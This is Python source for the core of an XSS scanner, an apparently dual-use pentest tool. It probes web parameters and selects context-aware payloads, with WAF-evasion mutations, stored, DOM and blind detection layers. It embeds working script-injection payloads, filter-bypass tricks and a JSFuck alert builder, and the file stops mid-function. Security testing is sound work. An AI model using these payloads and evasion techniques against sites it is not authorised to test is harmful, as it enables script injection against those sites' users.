"""XSS scanner core: orchestrates reflection probing, context-aware payload
selection, adaptive WAF evasion, and confirmation.

Detection layers (this is what makes it "comprehensive" vs. single-technique
tools):
  L1 Reflected  - probe reflection, classify context, fire context payloads.
  L2 WAF-evade  - on block / non-confirm, mutate with transform families.
  L3 DOM        - static source->sink taint analysis of client code.
  L4 Stored     - inject then re-fetch a "view" page to catch persisted XSS.
  L5 Blind/OOB  - (optional) inject out-of-band callback payloads with unique
                  tokens, then poll a callback listener to CONFIRM blind XSS.
  L6 Headless   - optional real-browser dialog capture for proof + DOM XSS.
"""
from __future__ import annotations

import base64
import re
import secrets
import threading
import urllib.parse
from concurrent.futures import ThreadPoolExecutor

from . import payloads, transform
from .budget import BudgetExhausted
from . import context as ctx
from . import waf as wafmod
from . import verifier
from . import dom as dommod  # noqa: F401  (Mixin 运行时引用:scanner 由 Mixin 组合,静态分析看不见)
from . import dom_engine
from . import poc as pocmod
from .oob import OOBListener
from .requester import Requester, CountingRequester
# New detection modules (Phase 1+): mXSS, DOM clobber, template SSTI,
# JSONP callback, CSP analysis, polyglot, WAF bypass chains.  These modules
# are only referenced by the Mixin classes below; import them anyway so
# their module-level side effects (e.g. layer registration) run at startup.
from . import mutation as mxss_mod  # noqa: F401  (Mixin 运行时引用:scanner 由 Mixin 组合,静态分析看不见)
from . import dom_clobber as clobber_mod  # noqa: F401  (Mixin 运行时引用:scanner 由 Mixin 组合,静态分析看不见)
from . import template as tpl_mod  # noqa: F401  (Mixin 运行时引用:scanner 由 Mixin 组合,静态分析看不见)
from . import jsonp as jsonp_mod  # noqa: F401  (Mixin 运行时引用:scanner 由 Mixin 组合,静态分析看不见)
from . import csp as csp_mod
from . import document_kind as doc_kind_mod
from . import polyglot as poly_mod  # noqa: F401  (Mixin 运行时引用:scanner 由 Mixin 组合,静态分析看不见)
from . import bypass as bypass_mod
# Phase 13: advanced payload engineering.
#   - ctx_mutation: context-aware mutation engine (replaces the static
#     _DEFAULT_TRANSFORMS list with per-context mutation variants).
#   - multi_encode: multi-encoding chains (URL x2 + HTML + JS unicode, etc.)
#     for bypassing WAFs that decode specific encodings.
from . import ctx_mutation as ctx_mut
from . import multi_encode as me_mod
# Phase 31: reflection profile (DalFox-style sandwich probe + ZAP strip
# feedback) -- prioritizes payloads/transforms from observed filtering.
from . import reflection_profile as rp_mod
# Phase 32: generative payload builder (XSStrike-inspired) -- constructs
# payloads from SURVIVING characters only.
from . import generator as gen_mod
# Phase 34: pre-encoding pipeline (DalFox-inspired) -- re-wraps payloads
# into base64/JWT/JSON containers detected from the original param value.
from . import pre_encode as pre_mod
# Crawler enhancements (Phase 3): JS miner, form miner, param miner.
# Imported for Mixin runtime availability; scanner_crawl does its own import.
from . import js_miner, form_miner, param_miner  # noqa: F401  (Mixin 运行时引用:scanner 由 Mixin 组合,静态分析看不见)
# Phase 18: SPA headless crawler (Playwright-driven, replaces BS4 for SPAs).
from . import spa_crawler as spa_mod  # noqa: F401  (Mixin 运行时引用:scanner 由 Mixin 组合,静态分析看不见)
# Reporting enhancements (Phase 6): CVSS scoring + replay PoC.
from . import cvss as cvss_mod
from . import replay as replay_mod
from . import verify_fix as verifyfix_mod
# Phase 20-3: scan coverage tracker -- records which layers/params/payloads
# were exercised per endpoint so the report can prove comprehensiveness.
from . import coverage as cov_mod
from .logger import get_logger
from .parser_utils import bs_parser as _bs_parser  # noqa: F401  (Mixin 运行时引用:scanner 由 Mixin 组合,静态分析看不见)

SEVERITY_ORDER = {"high": 3, "medium": 2, "low": 1, "info": 0}

# Phase 262: JS reflection contexts where a target that escapes or strips
# quote characters invalidates the normal ``alert('token')`` stamp (turning
# it into ``alert(\'token\')`` or ``alert(token)``).  After the standard
# candidate loop fails, one bounded retry uses a quote-free regex stamp
# (``alert(/token/)``) on these shapes.  Keys are contexts; values are the
# small fixed payload set worth retrying in each.
_QUOTE_FREE_JS_FALLBACKS = {
    "script_string_sq": (
        "</script><script>alert(1)</script>",
        "\\';alert(1)//",
    ),
    "script_string_dq": (
        "</script><script>alert(1)</script>",
    ),
    "script_template": (
        "</script><script>alert(1)</script>",
        "${alert(1)}",
        "`;alert(1)//",
    ),
    "script_block": (
        "alert(1)",
        "x;alert(1);//",
    ),
}

# Phase 263: markup reflection contexts where a non-WAF target may decode
# nested transport/encoding layers (triple URL, one-pass HTML entities,
# Base64-then-URL) before reflecting.  The main loop already covers fullwidth
# NFKC via its ``fullwidth`` transform; this bounded fallback covers the
# decode stacks the static transform list does not contain.
_ENCODED_REFLECTION_CONTEXTS = frozenset({
    "html_element", "svg_context", "math_context",
})

# Phase 264: single-pass tag-regex filters (``<[^>]+>``) only strip COMPLETE
# tags.  An unterminated tag with a trailing space leaves the handler value
# valid, and the page markup after the reflection point supplies the closing
# ``>`` (XSSMaze edgefilter-level2).
_UNTERMINATED_TAG_PAYLOADS = (
    "<img src=x onerror=alert(1) ",
    "<svg onload=alert(1) ",
)

# Phase 266: bare event-attribute injections for endpoints that strip angle
# brackets and remove only a list of common handler names from inside an open
# tag (<div REFLECTION>).  ``ondblclick``/``onpointerover`` survive the common
# denylists; ``ononclickclick`` defeats a single-pass filter that removes
# ``onclick`` once, rejoining into a live ``onclick`` attribute.
_EVENT_ATTR_FALLBACKS = (
    (" ondblclick=alert(1) x=", None),
    (" onpointerover=alert(1) x=", None),
    (" ononclickclick=alert(1) x=", " onclick=alert(1) x="),
)


def _fullwidth_markup(s: str) -> str:
    """Map ASCII punctuation to fullwidth forms, keeping alphanumerics/``_``.

    Phase 263: an NFKC-normalising target turns the fullwidth punctuation back
    into ``<svg onload=...>`` while the probe token stays byte-identical
    (``t_fullwidth`` converts the token itself, which makes the scanner's
    token-presence guard skip the variant before it is ever sent).
    """
    out = []
    for ch in s:
        o = ord(ch)
        if 0x21 <= o <= 0x7E and not (ch.isalnum() or ch == "_"):
            out.append(chr(o - 0x21 + 0xFF01))
        else:
            out.append(ch)
    return "".join(out)

_log = get_logger("scanner")

# A small, high-yield transform combo set used when a payload is blocked.
# Combinations are ordered by realistic bypass payoff; the engine stops at
# `max_transforms` entries (default 12) so coverage scales with the flag.

from .findings import (Finding, EVIDENCE_OOB, _DEFAULT_TRANSFORMS,  # noqa: E402,F401  (Mixin 运行时引用:scanner 由 Mixin 组合,静态分析看不见)
                       _grade_evidence, _norm, _proof,
                       _safe_snippet, cap_unverified_severity,
                       extract_replay_token)
from .scanner_stored import StoredBlindMixin  # noqa: E402
from .scanner_layers import AdvancedLayerMixin  # noqa: E402
from .scanner_crawl import CrawlMixin  # noqa: E402
from .stealth import marker as _stem_marker  # noqa: E402


def json_leaf_paths(obj, prefix: str = "") -> list[str]:
    """Dotted/index paths of every scalar leaf in a JSON document.

    ``{"user": {"name": "a"}, "tags": ["x"]}`` ->
    ``["user.name", "tags[0]"]``
    """
    out: list[str] = []
    if isinstance(obj, dict):
        for k, v in obj.items():
            p = f"{prefix}.{k}" if prefix else str(k)
            out.extend(json_leaf_paths(v, p))
    elif isinstance(obj, list):
        for i, v in enumerate(obj):
            out.extend(json_leaf_paths(v, f"{prefix}[{i}]"))
    else:
        if prefix:
            out.append(prefix)
    return out


def _set_json_leaf(obj, path: str, value) -> None:
    """Set a scalar leaf at a dotted/index path (``a.b[0].c``), in place."""
    tokens: list = []
    for tok in path.split("."):
        m = re.match(r"^([^\[\]]*)((?:\[\d+\])*)$", tok)
        base, idxs = m.group(1), m.group(2)
        if base:
            tokens.append(base)
        tokens.extend(int(i) for i in re.findall(r"\[(\d+)\]", idxs))
    cur = obj
    for t in tokens[:-1]:
        cur = cur[t]
    cur[tokens[-1]] = value


# Phase 268: letters-free JavaScript (JSFuck) call to alert(<numeric token>).
# XSSMaze jf-xss-level1 strips every ASCII letter from the query before
# reflecting it as a bare script statement, so the payload must be built from
# []()!+ only.  The token is a bare numeric literal (outside any string), so
# verify_semantic can locate the executed call without letters in the payload.
def _build_letter_free_alert_call() -> str:
    false_s = "(![]+[])"          # "false"
    true_s = "(!![]+[])"          # "true"
    undef_s = "([][[]]+[])"       # "undefined"

    def _num(n: int) -> str:
        if n == 0:
            return "+[]"
        return "+!![]" + "+!![]" * (n - 1)

    def _ch(expr: str, idx: int) -> str:
        return f"({expr})[{_num(idx)}]"

    def _cat(parts) -> str:
        return "(" + "+".join(parts) + ")"

    # "filter" from false/true/undefined character indices.
    filter_s = _cat([
        _ch(false_s, 0), _ch(undef_s, 5), _ch(false_s, 2),
        _ch(true_s, 0), _ch(false_s, 4), _ch(true_s, 1),
    ])
    filter_prop = f"[][{filter_s}]"       # Array.prototype.filter
    filter_src = f"({filter_prop}+[])"    # function source string
    # "constructor" from the function source + false/true character indices.
    ctor_s = _cat([
        _ch(filter_src, 3), _ch(filter_src, 6), _ch(filter_src, 2),
        _ch(false_s, 3), _ch(true_s, 0), _ch(true_s, 1),
        _ch(true_s, 2), _ch(filter_src, 3), _ch(true_s, 0),
        _ch(filter_src, 6), _ch(true_s, 1),
    ])
    func_ctor = f"{filter_prop}[{ctor_s}]"   # Function constructor
    # "return alert" assembled from the same built-in strings.
    ret_alert = _cat([
        _ch(true_s, 1), _ch(false_s, 4), _ch(true_s, 0),
        _ch(true_s, 2), _ch(true_s, 1), _ch(undef_s, 1),
        _ch(filter_src, 8), _ch(false_s, 1), _ch(false_s, 2),
        _ch(false_s, 4), _ch(true_s, 1), _ch(true_s, 0),
    ])
    return f"{func_ctor}({ret_alert})()"


_JSF_ALERT_CALL = _build_letter_free_alert_call()


def _letter_free_alert_js(num_token: str) -> str:
    """Return ``alert(<num_token>)`` in letter-free JSFuck syntax."""
    return f"{_JSF_ALERT_CALL}({num_token})"


class Scanner(StoredBlindMixin, AdvancedLayerMixin, CrawlMixin):
    def __init__(self, requester: Requester | None = None,
                 use_headless: bool = False, max_transforms: int = 12,
                 max_payloads: int = 14, crawl: bool = False,
                 crawl_depth: int = 2, scope: str | None = None,
                 threads: int = 1, oob: OOBListener | None = None,
                 dom_engine: str = "auto", verbose: bool = False,
                 progress=None, checkpoint=None,
                 custom_payloads: list[str] | None = None,
                 advanced_layers: bool = True,
                 crawl_engine: str = "auto",
                 scenario_file: str | None = None,
                 param_wordlist: list[str] | None = None,
                 max_requests: int | None = None,
                 max_requests_per_endpoint: int | None = None,
                 upload_fields: list[str] | None = None,
                 bav: bool = False,
                 poc_include_auth: bool = False,
                 poc_verify: bool = True,
                 xsleak_audit: bool = False,
                 auth_headers: dict | None = None,
                 auth_cookies: list | None = None,
                 auth_local_storage: dict | None = None,
                 skip_params: set | None = None):
        self.req = requester or Requester()
        # Phase 184: parameters the operator asked to skip entirely
        # (--skip-param).  Applied to the L1 probe loop AND hidden-param
        # mining; deliberately NOT to scenario matching (an operator who
        # named a stored-XSS scenario for a param overrides the skip).
        self.skip_params = {str(p).strip().lower()
                            for p in (skip_params or ()) if str(p).strip()}
        self.use_headless = use_headless
        self.max_transforms = max_transforms
        self.max_payloads = max_payloads
        self.crawl = crawl
        self.crawl_depth = max(0, int(crawl_depth))
        # Scope: when set, only crawl URLs that start with this prefix (in
        # addition to the same-origin check).  None -> same-origin only.
        self.scope = scope
        self.threads = max(1, int(threads))
        self.oob = oob
        self.verbose = verbose
        self.findings: list[Finding] = []
        self.requests_made = 0
        self.waf_name = None
        self._lock = threading.Lock()
        # Phase 48: upload-file field names to multipart-probe on POST
        # endpoints (multipart filename XSS).  Empty -> no upload probing.
        self.upload_fields: list[str] = list(upload_fields or [])
        # Phase 82: BAV follow-up probes on hidden-param miner findings.
        self.bav = bool(bav)
        # Phase 48: whether generated PoCs may embed the session cookies /
        # auth headers used during the scan (OFF by default -- reports are
        # often shared with people who should not receive the tester's
        # authenticated session).
        self.poc_include_auth = bool(poc_include_auth)
        # Phase 135: replay each finding's own PoC once, so "reproducible"
        # is measured rather than asserted.  ON by default -- it is one
        # request per *confirmed finding* (findings are rare) and it is the
        # only thing that distinguishes a PoC that works from one that does
        # not.  --no-poc-verify turns it off.
        self._poc_verify = bool(poc_verify)
        # Phase 53: target XS-Leaks surface audit (OFF by default; enabled
        # with --audit-xs-leaks).  Records a low xs_leak_surface finding for
        # pages that set none of the cross-origin isolation / framing
        # headers.  Opt-in so ordinary scans don't gain an info/low note on
        # every headerless site.
        self.xsleak_audit = bool(xsleak_audit)
        # Phase 150: authenticated session state for the real-browser DOM
        # layer.  Without it the browser confirms sinks on authenticated
        # routes as an anonymous visitor (401/login wall), while every
        # requests-based layer scans them logged-in -- the layers DISAGREE
        # on what page they looked at.
        self.auth_headers: dict = dict(auth_headers or {})
        self.auth_cookies: list = list(auth_cookies or [])
        self.auth_local_storage: dict = dict(auth_local_storage or {})
        # Phase 48: per-thread request context (params/data of the endpoint
        # currently being probed) -- lets the _add funnel attach the original
        # form fields (hidden CSRF tokens etc.) to confirmed findings so the
        # generated PoC replays against CSRF-protected endpoints.  Thread-
        # local because _scan_param runs in a thread pool.
        self._tl = threading.local()
        # Dynamic DOM engine: 'auto' uses a real browser when Playwright is
        # installed, 'playwright' forces it, 'static' disables it (heuristic
        # only). Confirmed dynamic hits are high-confidence; static-only
        # candidates are kept as medium/low hints.
        self._dom_mode = dom_engine
        self._dom_engine = self._resolve_dom_engine()
        # Pending blind injections awaiting an OOB callback: each entry holds
        # the unique token + where it was injected, so collect_oob() can map a
        # received beacon back to a confirmed finding.
        self._oob_pending: list[dict] = []
        self._oob_started = False
        # Phase 46 (pentest-readiness): blind payloads often fire only when
        # an admin views a page minutes later -- a fixed 12s window missed
        # everything.  oob_timeout feeds collect_oob()'s default poll
        # window; oob_keep_listening keeps the listener armed after the
        # first collect so late beacons can still be attributed.
        self.oob_timeout: float = 12.0
        self.oob_keep_listening: bool = False
        # Progress reporter (Phase 7): optional callback-based progress.
        self._progress = progress
        # Checkpoint (Phase 7): optional save/resume support.
        self._checkpoint = checkpoint
        # Custom payloads (Phase 7): user-supplied payload list appended to
        # the built-in corpus so users can extend coverage without editing
        # payloads.json.
        self._custom_payloads = custom_payloads or []
        # Advanced layers (Phase 9-11): postMessage, prototype pollution,
        # service worker, web worker, open redirect, framework DOM XSS,
        # header/path/cookie/error injection.  Enabled by default.
        self._advanced_layers = advanced_layers
        # Phase 18: SPA headless crawler engine selection.
        #   "auto"   -> use SpaCrawler if Playwright is available, else BS4
        #   "spa"    -> force SpaCrawler (degrades to BS4 if unavailable)
        #   "static" -> always use the BS4 _crawl() (legacy behavior)
        self.crawl_engine = crawl_engine
        # Phase 20-3: coverage tracker.  Always instantiated; the report
        # builder picks it up via ``scanner.coverage``.  Layer/param/payload
        # events are recorded from each detection method below.
        self.coverage = cov_mod.CoverageTracker()
        # Phase 41: declarative multi-step scenarios (Nuclei-inspired).
        # Param-level, reflection-independent (stored write endpoints often
        # never echo); loaded once, executed per matching param in
        # scan_endpoint.
        self.scenarios: list[dict] = []
        if scenario_file:
            try:
                from . import scenarios as sc_mod
                self.scenarios = sc_mod.load_scenarios(scenario_file)
            except Exception as e:
                _log.warning("scenario file could not be loaded: %s", e)
        # Phase 43: operator-supplied hidden-parameter candidates
        # (--param-wordlist).  Prepended to the built-in list by
        # param_miner.merged_candidates during crawl-time param mining.
        self.param_wordlist: list[str] = list(param_wordlist or [])
        # Phase 46: JSON-body carrier.  When set, body params are the LEAF
        # paths of this document (dot/index notation, e.g. "user.name",
        # "tags[0]") and every body probe is sent as application/json
        # (Requester translates the JsonBody wrapper).  Previously the
        # main reflection loop only ever sent form-encoded bodies, so
        # JSON APIs -- the majority of modern POST endpoints -- could not
        # be tested at all (pentest audit P0).
        self.json_body: dict | None = None
        # Phase 180: cooperative cancellation.  jobs.py sets this to the
        # Job's _cancel_requested event; _check_cancel() raises at every
        # request boundary.  (Phase 129's comment promised this wiring --
        # it was never implemented, so cancel only took effect when the
        # scan ENDED; a dying target delayed cancellation by minutes.)
        self.cancel_event: threading.Event | None = None
        # Phase 46: request budget (pentest-readiness).  A shared Budget
        # object is attached to the requester so every worker clone spends
        # against the same caps; BudgetExhausted stops scan_target
        # gracefully (findings so far are still reported).
        from .budget import Budget
        # Prefer a budget already attached to the requester (main() creates
        # ONE shared Budget for the whole run, batch mode included).
        self.budget = getattr(self.req, "budget", None) or Budget(
            max_total=max_requests,
            max_per_endpoint=max_requests_per_endpoint)
        if (max_requests or max_requests_per_endpoint) \
                and getattr(self.req, "budget", None) is None:
            self.req.budget = self.budget

    def _resolve_dom_engine(self):
        de = self._dom_mode
        if isinstance(de, dom_engine.DynamicDomAnalyzer):
            return de
        if de == "static":
            return None
        # 'auto': only if Playwright is importable; 'playwright': force (will
        # degrade gracefully inside analyze() if the browser can't launch).
        if de == "auto" and not dom_engine.DynamicDomAnalyzer.available():
            return None
        try:
            return dom_engine.DynamicDomAnalyzer(
                auth_headers=self.auth_headers,
                auth_cookies=self.auth_cookies,
                auth_local_storage=self.auth_local_storage)
        except Exception:
            return None

    # -- public API --------------------------------------------------------
    def scan_target(self, url: str, method: str = "GET",
                    params: dict | None = None, data: dict | None = None,
                    oob_collect: bool = True):
        """Scan a single endpoint, plus (optionally) crawled sub-endpoints.

        When an OOB listener is configured, blind payloads are injected during
        scanning; `collect_oob()` is called automatically at the end unless
        `oob_collect=False` (use that when you will also call `scan_stored`
        and want to finalize blind findings once, after both passes).
        """
        endpoints = [(url, method, params or {}, data or {})]
        if self.crawl:
            # Phase 18: dispatch to SPA headless crawler or legacy BS4
            # crawler based on the configured engine.  SpaCrawler falls
            # back to _crawl() internally when Playwright is unavailable.
            engine = (self.crawl_engine or "auto").lower()
            if engine in ("auto", "spa"):
                endpoints.extend(self._crawl_spa(url))
            else:
                endpoints.extend(self._crawl(url))
            # Phase 32: signature-level endpoint dedup (DalFox-style).
            # Crawl output like /search?q=1, /search?q=2, ... shares one
            # signature (method + host + path + param-name sets) and only
            # needs ONE scan pass, so paginated crawl sets can't exhaust
            # the request budget.  The user entry point always survives.
            endpoints = self._dedupe_endpoint_signatures(endpoints)
        # Phase 21-2: probe each endpoint for hidden parameters that the
        # server accepts but aren't visible in the UI (debug, redirect,
        # callback, ...).  Discovered params are merged into the endpoint's
        # param dict so the reflection layer tests them.  Only the first
        # `max_payloads` candidates per endpoint are probed to keep the
        # request budget bounded.
        if self._advanced_layers:
            try:
                from urllib.parse import urlparse
                merged: list = []
                enriched = False
                for ep_url, ep_method, ep_params, ep_data in endpoints:
                    # Phase 21-2 coverage: record param_miner activation.
                    self.coverage.touch_layer(
                        ep_url, "L9_param_miner", ep_method,
                        detail=f"probing {len(ep_params or {})} known + "
                               "hidden candidates")
                    # A fragment-bearing endpoint is a client-side route
                    # (Phase 209).  Hidden-parameter mining sends server-side
                    # query names, and the server never sees the fragment --
                    # the DOM engine injects into the fragment itself.  The
                    # same server path is still mined as its own endpoint, so
                    # nothing is lost but the duplicate request ladder.
                    if urlparse(ep_url).fragment:
                        merged.append((ep_url, ep_method, ep_params, ep_data))
                        continue
                    extra_params = self._mine_hidden_params(
                        ep_url, ep_method, ep_params, ep_data,
                        bav=self.bav)
                    if extra_params:
                        new_params = {**ep_params, **extra_params}
                        merged.append((ep_url, ep_method, new_params, ep_data))
                        enriched = True
                    else:
                        merged.append((ep_url, ep_method, ep_params, ep_data))
                if enriched:
                    endpoints = merged
                    if self.verbose:
                        _log.debug("[*] param_miner: enriched endpoints with "
                              "hidden parameters")
            except Exception as e:
                _log.warning("param_miner integration error: %s", e,
                             exc_info=self.verbose)
            # Phase 273: enrichment can collapse two crawl entries into one
            # signature (a bare link /form? plus the form-miner endpoint
            # /form?q=... where hidden-param mining discovers the same q).
            # Phase-32 dedup ran before enrichment, so the same endpoint was
            # then scanned twice and each pass emitted a reflected finding.
            # Re-dedup after enrichment; entry 0 still always survives.
            endpoints = self._dedupe_endpoint_signatures(endpoints)
        # Phase 259: bounded same-page form discovery.  `--crawl` walks the
        # whole site, but the default single-URL scan used to skip the page's
        # own <form> entirely -- so a POST endpoint that renders its input on
        # GET (stored XSS, comment forms, PDF generators) was only ever
        # probed through its query string.  Discover forms on the entry page
        # itself (no link following), fill them, and append the ones that are
        # not already covered.  Skipped when --crawl already ran, and the
        # helper refuses destructive / credential / file-upload forms.
        json_endpoints = []
        same_page_forms = []
        if (not self.crawl and str(method).upper() == "GET"):
            try:
                existing_keys = set()
                for e_url, e_method, e_params, e_data in endpoints:
                    existing_keys.add((
                        str(e_method).upper(),
                        e_url.rstrip("/"),
                        tuple(sorted((e_params or {}).keys())),
                        tuple(sorted((e_data or {}).keys())),
                    ))
                for form_ep in self._discover_same_page_forms(url, params):
                    f_url, f_method, f_params, f_data = form_ep
                    key = (
                        str(f_method).upper(),
                        f_url.rstrip("/"),
                        tuple(sorted((f_params or {}).keys())),
                        tuple(sorted((f_data or {}).keys())),
                    )
                    if key in existing_keys:
                        continue
                    existing_keys.add(key)
                    endpoints.append((f_url, f_method, f_params, f_data))
                    same_page_forms.append(form_ep)
            except Exception as e:
                _log.warning("same-page form discovery error: %s", e,
                             exc_info=self.verbose)
            # Phase 265: inline scripts sometimes submit JSON bodies (XHR /
            # fetch / axios) instead of an HTML form POST.  Discover those
            # same-origin JSON POST endpoints and scan them with the existing
            # JSON-body carrier after the normal endpoint loop.
            if getattr(self, "json_body", None) is None:
                try:
                    json_endpoints = self._discover_same_page_json_apis(
                        url, params)
                except Exception as e:
                    _log.warning("same-page json discovery error: %s", e,
                                 exc_info=self.verbose)
        # Checkpoint resume: skip endpoints already scanned in a prior run.
        if self._checkpoint:
            endpoints = [ep for ep in endpoints
                         if not self._checkpoint.is_scanned(ep[0])]
        # Phase 33: audit-priority ordering (Burp-style) -- high-value
        # endpoints (many params / POST / interesting paths) are scanned
        # first so long runs surface findings as early as possible.
        endpoints = self._audit_priority(endpoints)
        total = len(endpoints)
        if self._progress:
            self._progress.on_start(total)
        if self.threads > 1 and len(endpoints) > 1:
            from .budget import BudgetExhausted, CircuitOpen
            try:
                with ThreadPoolExecutor(max_workers=self.threads) as ex:
                    futures = []
                    for i, ep in enumerate(endpoints):
                        if self._progress:
                            self._progress.on_endpoint_start(ep[0], i + 1, total)
                        futures.append(ex.submit(self.scan_endpoint, *ep,
                                                 req=self.req.clone()))
                    for f in futures:
                        f.result()  # propagate exceptions
            except (BudgetExhausted, CircuitOpen) as e:
                _log.warning("[!] Scan stopped early (%s) -- findings so "
                             "far: %d", e, len(self.findings))
        else:
            from .budget import BudgetExhausted, CircuitOpen
            for i, ep in enumerate(endpoints):
                if self._progress:
                    self._progress.on_endpoint_start(ep[0], i + 1, total)
                before = len(self.findings)
                try:
                    self.scan_endpoint(*ep)
                except (BudgetExhausted, CircuitOpen) as e:
                    _log.warning("[!] Scan stopped early (%s) -- findings "
                                 "so far: %d", e, len(self.findings))
                    break
                after = len(self.findings)
                if self._checkpoint:
                    self._checkpoint.mark_scanned(ep[0])
                    self._checkpoint.add_findings(self.findings[before:after])
                    self._checkpoint.requests_made = self.requests_made
                    self._checkpoint.waf_name = self.waf_name
                    self._checkpoint.save()
                if self._progress:
                    self._progress.on_endpoint_done(ep[0], after - before)
        if json_endpoints:
            from .budget import BudgetExhausted, CircuitOpen
            for j_url, j_method, j_params, j_doc in json_endpoints:
                self._check_cancel()
                try:
                    self._scan_json_endpoint(j_url, j_method, j_params, j_doc)
                except (BudgetExhausted, CircuitOpen) as e:
                    _log.warning("[!] JSON endpoint scan stopped early (%s)",
                                 e)
                    break
        # Phase 268: form POSTs may create session/server state that the entry
        # page renders on the next GET (stored preview).  Bounded roundtrip on
        # a private session clone; finding lands on the viewer page_url.
        if same_page_forms:
            try:
                self._try_same_page_form_stored(url, params, same_page_forms)
            except Exception as e:
                _log.warning("same-page stored form check error: %s", e,
                             exc_info=self.verbose)
        if self.oob and oob_collect:
            self.collect_oob()
        if self._progress:
            self._progress.on_done(len(self.findings), self.requests_made)
        return self.findings

    def _scan_json_endpoint(self, url, method, params, json_doc):
        """Phase 265: scan one discovered JSON-body endpoint.

        ``self.json_body`` is the existing Phase 46 JSON carrier, a
        scanner-wide switch read by ``scan_endpoint`` and ``_set_param``.
        Discovery runs between endpoint batches so temporarily swapping it
        around one sequential scan cannot race another worker.
        """
        previous = self.json_body
        self.json_body = json_doc
        try:
            self.scan_endpoint(url, method, params or {}, {},
                               req=self.req.clone())
        finally:
            self.json_body = previous

    def scan_endpoint(self, url, method="GET", params=None, data=None,
                      req: Requester | None = None):
        req = req or self.req
        params = dict(params or {})
        data = dict(data or {})
        # Phase 20-3: mark endpoint scan start for coverage tracking.
        self.coverage.start_endpoint(url, method)
        param_items = [(p, False) for p in params] + \
                      [(p, True) for p in data]
        # Phase 46: JSON-body mode -- body params are the LEAF paths of the
        # JSON document (deep traversal, e.g. "user.profile.name",
        # "tags[0]"), so nested API bodies get full payload coverage.
        if self.json_body is not None:
            param_items = [(p, False) for p in params] + \
                          [(path, True)
                           for path in json_leaf_paths(self.json_body)]
        # Phase 184: operator --skip-param.  Case-insensitive; getattr for
        # __new__-built scanners (tests skip __init__).
        _skip = getattr(self, "skip_params", None) or set()
        if _skip:
            param_items = [(p, b) for p, b in param_items
                           if str(p).lower() not in _skip]
            # Phase 185: the same names must leave the request itself, not
            # just the iteration list.  Bound once here so every side layer
            # below (upload probes, scenarios, DOM, JSONP/CSP/CORS, request
            # layers) sees the filtered pair without editing each of them.
            # _scan_param re-filters per request, which is the path that
            # actually protects the dither request.
            params, data = self._skip_filtered(params, data)
        # L1/L2/L5 over each reflected parameter (parallel when threads>1).
        _findings_before_params = len(self.findings)
        if self.threads > 1 and len(param_items) > 1:
            with ThreadPoolExecutor(max_workers=self.threads) as ex:
                futures = []
                for p, is_body in param_items:
                    futures.append(ex.submit(
                        self._scan_param, req.clone(), url, method,
                        params, data, p, is_body))
                for f in futures:
                    f.result()
        else:
            for p, is_body in param_items:
                self._scan_param(req, url, method, params, data, p, is_body)
        # Phase 261: if the value probe produced nothing, try the parameter
        # *name* itself as the carrier.  Endpoints that only list received
        # keys (`Parameters: search, ...`) never echo a value marker, so the
        # normal loop returns at reflection check; one synthetic key catches
        # that whole family.  Skipped when this endpoint already confirmed.
        if (len(self.findings) == _findings_before_params
                and (params or data)):
            try:
                self._scan_param_key_xss(req, url, method, params, data)
            except Exception as e:
                if self.verbose:
                    _log.debug("    [!] param-key layer error: %s", e)
        # Phase 48/63: multipart upload probing.  Only when the operator
        # named upload fields (--upload-field) AND this is a body-carrying
        # endpoint (POST, or PUT/PATCH for RESTful uploads) -- upload XSS
        # rides the *filename*, a carrier the text-param loop above can
        # never reach.  Skipped in JSON-carrier mode (an upload endpoint
        # does not parse JSON bodies).
        if self.upload_fields and method.upper() in ("POST", "PUT", "PATCH") \
                and self.json_body is None:
            from .upload_probe import probe_upload
            for uf in self.upload_fields:
                self.coverage.touch_layer(
                    url, "L9_upload_filename", method,
                    detail=f"field='{uf}'")
                try:
                    for f in probe_upload(req, url, uf, method=method,
                                          data=data, params=params):
                        self._add(f)
                except Exception as e:
                    if self.verbose:
                        _log.debug("upload probe failed for %s: %s", uf, e)
        # Phase 41: declarative multi-step scenarios.  Param-level and
        # reflection-independent (stored write endpoints often never echo)
        # -- each matching scenario runs once per param after the regular
        # probe loop.  A transport/confirm failure never aborts the scan.
        if self.scenarios:
            from . import scenarios as sc_mod
            for p, p_is_body in param_items:
                for sc in self.scenarios:
                    if not sc_mod.scenario_matches(sc, p):
                        continue
                    self.coverage.touch_layer(
                        url, "L9_scenario", method, detail=sc.get("id", ""))
                    try:
                        sc_mod.run_scenario(self, req, url, p, p_is_body, sc)
                    except Exception as e:
                        if self.verbose:
                            _log.debug("scenario %s failed: %s",
                                       sc.get("id"), e)
        # L3 DOM analysis on the rendered page -- returns the fetched
        # page HTML AND response so the page-level advanced layers below
        # can reuse them instead of issuing duplicate GETs on the same URL.
        # Phase 28-4: build the full URL with query params so page-level
        # layers (e.g. import map analysis) can detect user-controlled
        # reflection in the page HTML.
        page_url = url
        if method == "GET" and params:
            try:
                from urllib.parse import urlencode
                qs = urlencode(params)
                if qs:
                    page_url = url + ("&" if "?" in url else "?") + qs
            except Exception:
                pass
        page_text, page_resp = self._scan_dom(req, page_url)
        # Phase 258: if the GET followed a redirect to a different document,
        # the response/header layers would otherwise describe the DESTINATION
        # page under this endpoint's URL.  Skip the destination-derived page
        # layers; request-probing layers below still target the original URL.
        redirected_doc = bool(
            page_resp is not None
            and doc_kind_mod.is_cross_document_redirect(
                page_url, getattr(page_resp, "url", "") or ""))
        # L7 Advanced detection layers (Phase 1+):
        #   - JSONP callback injection (probes common callback param names).
        #   - CSP analysis (parses Content-Security-Policy header, reports
        #     bypass paths).  Always runs -- it's a single header parse.
        #     Phase 21-3: reuse the response already fetched by _scan_dom
        #     to avoid a redundant duplicate GET for the same URL.
        #   - mXSS / DOM clobber / template SSTI are tied to reflection, so
        #     they run inside _scan_param when a marker is reflected.
        self._scan_jsonp(req, url, method, params, data)
        if not redirected_doc:
            self._scan_csp(req, url, resp=page_resp)
        # Phase 51: target-level CORS audit (once per origin, two probes).
        self._scan_cors(req, url)
        # Phase 53: XS-Leaks surface audit (opt-in, reuses page_resp).
        if str(method).upper() == "GET" and not redirected_doc:
            self._scan_xsleak_audit(url, resp=page_resp)
        # L8 Modern XSS vectors (Phase 9-11): postMessage, prototype
        # pollution, service worker, web worker, open redirect, framework
        # DOM XSS, header/path/cookie/error injection.  Each layer is
        # guarded internally so a bug in one never breaks the main scan.
        if self._advanced_layers:
            try:
                from . import advanced_layers
                # Page-level layers share one fetched HTML to avoid
                # re-fetching the same page 6 times.  Reuse the HTML
                # already fetched by _scan_dom above (one GET per endpoint
                # instead of two).
                if page_resp is None:
                    try:
                        page_resp = req.get(page_url)
                        self._bump()
                        page_text = page_resp.text or ""
                    except Exception:
                        page_text = ""
